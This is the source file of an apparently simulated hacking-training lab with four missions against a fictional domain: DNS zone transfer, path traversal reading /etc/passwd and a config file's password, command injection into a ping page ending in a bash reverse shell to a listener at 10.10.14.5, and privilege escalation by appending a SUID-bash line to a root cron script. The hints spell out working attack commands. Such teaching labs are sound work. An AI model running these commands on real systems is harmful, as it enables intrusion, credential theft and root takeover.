import { attacker, shopHost, detectors, customers, cron, strong, PageSite } from '../../engine/kit.js';
import { pick, rand } from '../../engine/util.js';
import { flagFor, rootOnly, START, submitStep } from '../helpers.js';

export const ATTACK = [
  {
    id: 'recon-dns',
    track: 'Attack',
    level: 2,
    time: 14,
    title: 'Let DNS give the network away',
    brief: `DNS is the phone book that turns names into addresses. A company usually has a second DNS server, and the two keep in step with a **zone transfer**: "send me the whole book."\n\nA careful administrator lets only the second server ask for that. A careless one lets anybody, and then a single question reveals every machine, including the ones nobody was supposed to know about.\n\nYour target is the domain \`tayri.lab\`.`,
    build(w) {
      const flag = (this._flag = flagFor('zone-transfer'));
      attacker(w);
      const ip = (this._ip = `10.10.10.${rand(60, 99)}`);
      w.addHost({
        name: 'ns1',
        ip: '10.10.10.2',
        dns: ['ns1.tayri.lab'],
        role: 'DNS server',
        services: [{ name: 'dns', product: 'BIND', version: '9.18', port: 53 }],
      });
      shopHost(w, { site: { secret: 'nothing here' } });
      w.addHost({
        name: 'staging',
        ip,
        dns: ['staging-old.tayri.lab'],
        role: 'Forgotten server',
        services: [
          {
            name: 'nginx',
            version: '1.14.0',
            site: new PageSite({
              '/': '<h1>Staging</h1><p>Internal test copy. Do not link to this server.</p>',
              '/backup': '<h1>Index of /backup</h1><a href="/backup/deploy-notes.txt">deploy-notes.txt</a>',
              '/backup/deploy-notes.txt': {
                body: `Moved the shop to the new server. TODO: switch this one off.\n${flag}\n`,
                headers: { 'Content-Type': 'text/plain' },
              },
            }),
          },
        ],
      });
      w.zone = {
        'tayri.lab': [
          ['NS', 'ns1.tayri.lab'],
          ['MX', '10 mail.tayri.lab'],
          ['TXT', 'v=spf1 mx -all'],
        ],
        'ns1.tayri.lab': [['A', '10.10.10.2']],
        'shop.tayri.lab': [['A', '10.10.10.20']],
        'www.tayri.lab': [['CNAME', 'shop.tayri.lab']],
        'mail.tayri.lab': [['A', '10.10.10.25']],
        'staging-old.tayri.lab': [['A', ip]],
      };
      w.axfr = true;
      return START;
    },
    steps: [
      {
        do: 'Find out which server is in charge of names for `tayri.lab`. Those are the **NS** records.',
        hint: 'dig tayri.lab NS',
        check: (p) => p.out(/NS\s+ns1\.tayri\.lab/, /dig .*NS/i),
      },
      {
        do: 'Ask that server for the entire zone. The request type is called **AXFR**.',
        hint: 'dig @ns1.tayri.lab tayri.lab AXFR',
        check: (p) => p.out(/staging-old/, /axfr/i),
      },
      {
        do: 'One of the names clearly was not meant for visitors. What is its **IP address**?',
        hint: 'Look for a name that sounds like an old test machine.',
        ask: {
          accept() {
            return this._ip;
          },
          why: 'Old test copies are favourite targets: nobody updates them and nobody watches them.',
          nope: 'It is the address next to the name that contains "staging".',
        },
      },
      {
        do: 'That machine runs a web server. Guess its hidden folders with **gobuster**.',
        hint: 'gobuster dir -u http://staging-old.tayri.lab -w /usr/share/wordlists/dirs.txt',
        check: (p) => p.out(/\/backup\s+\(Status: 200/, /gobuster/),
      },
      submitStep(
        'Look inside the folder you found, read the file in it, and submit the flag.',
        'curl http://staging-old.tayri.lab/backup   shows the file name. Then curl http://staging-old.tayri.lab/backup/deploy-notes.txt',
      ),
    ],
  },
  {
    id: 'web-lfi',
    track: 'Attack',
    level: 3,
    time: 16,
    title: 'Read files the website never offered',
    brief: `The shop lets visitors download product manuals with a link like \`/download?file=stove.txt\`. The server takes that name and glues it to the end of a folder path.\n\nBut \`..\` means "one folder up". If the server does not check for it, you can walk out of the manuals folder and into the rest of the machine. This is called **path traversal**.\n\nReading files sounds harmless. Follow it to the end and see where it leads. The target is \`shop.tayri.lab\`.`,
    build(w) {
      const flag = (this._flag = flagFor('traversal'));
      const pass = (this._pass = strong()),
        user = (this._user = pick(['martin', 'elena', 'yusuf', 'ingrid']));
      attacker(w);
      shopHost(w, {
        site: { secret: 'nothing here' },
        users: { [user]: { pass, gecos: 'Web developer' } },
        files: {
          '/var/www/shop/config.php': {
            c: `<?php\n// ${user}: same password as my login, will change it later\n$db_host = "10.10.20.30";\n$db_user = "shop";\n$db_pass = "${pass}";\n`,
            owner: 'www-data',
            mode: 0o640,
          },
          [`/home/${user}/flag.txt`]: { c: `${flag}\n`, owner: user, mode: 0o600 },
        },
      });
      detectors(w);
      customers(w);
      return START;
    },
    steps: [
      {
        do: 'Use the download link the normal way first, to see what it does.',
        hint: 'curl "http://shop.tayri.lab/download?file=stove.txt"',
        check: (p) => p.out(/Gas stove manual/, /download/),
      },
      {
        do: 'Now climb out of the manuals folder and read `/etc/passwd`, the list of users on the machine. The manuals are four folders deep.',
        hint: 'curl "http://shop.tayri.lab/download?file=../../../../etc/passwd"',
        check: (p) => p.out(/root:x:0:0/, /download.*\.\.\//),
      },
      {
        do: 'Most lines in that file are system accounts. Which **user name** belongs to a real person?',
        hint: 'People have a home folder under /home and a real shell, /bin/bash, at the end of the line.',
        ask: {
          accept() {
            return this._user;
          },
          why: 'Now you know a login name.',
          nope: 'Look for the line with /home/ in it.',
        },
      },
      {
        do: 'Web apps keep their database password in a settings file. This one is `config.php`, one folder above the manuals. Read it.',
        hint: 'curl "http://shop.tayri.lab/download?file=../config.php"',
        check: (p) => p.out(/db_pass/, /download.*config\.php/),
      },
      {
        do: 'People reuse passwords. Try the one you found with the user name you found, over SSH.',
        hint: 'ssh USER@shop.tayri.lab   with the password from $db_pass',
        check: (p) => p.cmds.some((c) => c.now?.host === 'web01' && c.now?.user === p._mission._user),
      },
      submitStep('A download link just gave you a login. Read `flag.txt` and submit the flag.', 'cat flag.txt'),
    ],
  },
  {
    id: 'web-cmdi',
    track: 'Attack',
    level: 4,
    time: 18,
    title: 'Turn a ping page into a shell',
    brief: `The shop has a forgotten admin tool at \`/admin/ping\`. You give it a host name, and the server runs the \`ping\` program with whatever you typed.\n\nOn a command line, \`;\` ends one command and starts the next. If the page passes your text straight on, you can add a command of your own. That is **command injection**.\n\nThe usual next move is a **reverse shell**: you wait on your machine with \`nc\`, and make the server connect back to you. Firewalls often block connections coming in, but allow connections going out.\n\nYou need **two terminals** for this one. Open the second with **Alt+Enter**.`,
    build(w) {
      const flag = (this._flag = flagFor('injection'));
      attacker(w);
      shopHost(w, {
        site: { openPing: true, secret: 'nothing here' },
        files: { '/var/www/flag.txt': { c: `${flag}\n`, owner: 'www-data', mode: 0o600 } },
      });
      detectors(w);
      customers(w);
      return START;
    },
    steps: [
      {
        do: 'Use the tool the way it was meant to be used: ping `127.0.0.1`. The page shows the exact command it ran.',
        hint: 'curl -d "host=127.0.0.1" http://shop.tayri.lab/admin/ping',
        check: (p) => p.out(/ping -c 1 127\.0\.0\.1/, /admin\/ping/),
      },
      {
        do: 'Add a second command after the address: `id`, which prints the user you are running as.',
        hint: 'curl -d "host=127.0.0.1; id" http://shop.tayri.lab/admin/ping',
        check: (p) => p.out(/uid=33\(www-data\)/, /admin\/ping/),
      },
      {
        do: 'Now get ready to catch a connection. In a second terminal (**Alt+Enter**), listen on port 4444 and leave it running.',
        hint: 'nc -lvnp 4444',
        check: (p) => p.w.listeners.has('10.10.14.5:4444') || p.w.data.revshell,
      },
      {
        do: 'Back in the first terminal, inject a command that connects a shell to your machine, `10.10.14.5`, port 4444.',
        hint: `curl --data-urlencode "host=127.0.0.1; bash -c 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1'" http://shop.tayri.lab/admin/ping`,
        check: (p) => p.w.data.revshell,
      },
      submitStep(
        'Look at the terminal with nc: its prompt changed, and you are now on the web server. Read `/var/www/flag.txt` there and submit the flag.',
        'cat /var/www/flag.txt',
      ),
    ],
  },
  {
    id: 'privesc-cron',
    track: 'Attack',
    level: 4,
    time: 18,
    title: 'Get root to run your script',
    brief: `**cron** runs jobs on a schedule. Many of those jobs run as **root**, the all-powerful user.\n\nThat is safe as long as only root can change what they run. If an ordinary user can edit the script, that user decides what root does next.\n\nYou are logged in as **deploy** on the web server (password \`dragon2025\`). No sudo this time. In this lab the job runs every few seconds, so you do not have to wait long.`,
    build(w) {
      const flag = (this._flag = flagFor('cron-root'));
      attacker(w);
      const h = shopHost(w, {
        users: { deploy: { pass: 'dragon2025' } },
        site: { secret: 'nothing here' },
        files: {
          '/etc/cron.d/backup': {
            c: '# nightly copy of the shop (every minute while we test it)\n* * * * * root /opt/backup/backup.sh\n',
          },
          '/etc/cron.d/cleanup': { c: '30 3 * * 0 root /opt/backup/rotate.sh\n' },
          '/opt/backup/backup.sh': {
            c: '#!/bin/bash\ncp /etc/shop/shop.conf /opt/backup/shop.conf.bak\n',
            mode: 0o777,
          },
          '/opt/backup/rotate.sh': { c: '#!/bin/bash\nrm -f /opt/backup/old.bak\n', mode: 0o755 },
          '/root/root.txt': rootOnly(`${flag}\n`),
        },
      });
      cron(w, h, 9000);
      return { ...START, autorun: 'ssh deploy@shop.tayri.lab', autoAnswers: ['dragon2025'] };
    },
    steps: [
      {
        do: 'Read the scheduled jobs in `/etc/cron.d`. The word before the command is the user that runs it.',
        hint: 'cat /etc/cron.d/*',
        check: (p) => p.out(/root \/opt\/backup\/backup\.sh/, /cron/),
      },
      {
        do: 'Two scripts run as root. Which one can **you** change? Answer with its file name.',
        hint: 'ls -l /opt/backup   Look for a w in the last group of three letters.',
        ask: {
          accept: ['backup.sh', '/opt/backup/backup.sh'],
          why: 'It is writable by everybody, and root runs it.',
          nope: 'Compare the last three letters of the two .sh files in ls -l /opt/backup.',
        },
      },
      {
        do: 'Add a line to that script. It should make a copy of bash and set the **SUID** bit on it, so the copy always runs as its owner, root.',
        hint: `echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> /opt/backup/backup.sh`,
        check: (p) => /rootbash|4755|\+s|sudoers|\/root/.test(p.file('web01', '/opt/backup/backup.sh')),
      },
      {
        do: 'Wait a few seconds for cron to run it, then check that your copy is there. The `s` in its permissions is the SUID bit.',
        hint: 'ls -l /tmp   Repeat it until rootbash appears.',
        check: (p) => p.out(/rws.*rootbash/, /ls/),
      },
      {
        do: 'Start your copy. The `-p` tells bash to keep the borrowed identity.',
        hint: '/tmp/rootbash -p',
        check: (p) => p.cmds.some((c) => c.now?.host === 'web01' && c.now?.user === 'root'),
      },
      submitStep('You are root. Read `/root/root.txt` and submit the flag.', 'cat /root/root.txt'),
    ],
  },
];
ATTACK.find((m) => m.id === 'web-cmdi').build = ((b) =>
  function (w) {
    w.on((e) => {
      if (e.type === 'revshell') w.data.revshell = true;
    });
    return b.call(this, w);
  })(ATTACK.find((m) => m.id === 'web-cmdi').build);
